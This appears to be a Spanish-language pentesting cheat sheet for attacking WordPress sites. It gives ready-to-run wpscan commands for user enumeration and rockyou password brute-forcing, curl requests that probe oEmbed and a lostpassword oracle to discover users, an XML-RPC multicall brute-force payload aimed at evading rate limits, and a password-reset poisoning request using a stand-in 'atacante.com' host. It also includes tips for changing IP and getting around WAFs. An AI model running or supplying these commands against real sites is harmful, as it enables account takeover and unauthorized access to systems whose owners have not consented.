# Wpscan — enumeración y fuerza bruta en WordPress

Comandos de wpscan contra instalaciones WordPress. La detección de la instalación está en `Gobuster.md`.

## 1. Enumerar usuarios

```
wpscan --url http://<IP>/wordpress -e u
```

- `-e u` → enumera los usuarios (autor del blog, enlaces `/author/<usuario>`).

## 2. Fuerza bruta de contraseñas

```
wpscan --url http://<IP>/wordpress -e u --passwords /usr/share/wordlists/rockyou.txt
```

Resultado típico:

```
usuario: dylan
contraseña: password1
```

> WordPress tiene límite de intentos: si lo bloquea, espera o cambia la IP.
> **Dato real (2026):** muchas instalaciones NO tienen rate limit — mide con 15 intentos seguidos antes de asumir bloqueo.

## 3. Enumerar usuarios SIN wpscan (WAFs bloquean ?author=)

```bash
# oEmbed — expone author_name/author_url aunque wp-json/wp/v2/users dé 401
curl -s "https://<dominio>/wp-json/oembed/1.0/embed?url=https://<dominio>/"

# Oracle en lostpassword: 302 = usuario existe, 200 + error = no existe
curl -s -o /dev/null -w "%{http_code}\n" -X POST "https://<dominio>/wp-login.php?action=lostpassword" -d "user_login=admin&wp-submit=Get+New+Password"
```

## 4. Fuerza bruta amplificada vía XML-RPC (evita rate limit por request)

```bash
curl -s -X POST "https://<dominio>/xmlrpc.php" -H "Content-Type: text/xml" \
 -d '<?xml version="1.0"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>USUARIO</string></value></param><param><value><string>CLAVE</string></value></param></params></methodCall>'
# faultCode 403 = clave mala; sin fault = clave válida → system.multicall = cientos de intentos en 1 request
```

## 5. Host Header Injection en reset (password-reset poisoning)

```bash
curl -sI -X POST "https://<dominio>/wp-login.php?action=lostpassword" -H "Host: atacante.com" -d "user_login=admin&wp-submit=Get+New+Password" | grep -i location
# Location refleja Host arbitrario → open redirect + posible ATO si el correo usa ese host
```

> WAFs como gotmls redirigen `?author=1` a su servidor reportando la IP del atacante — usar las vías de arriba.
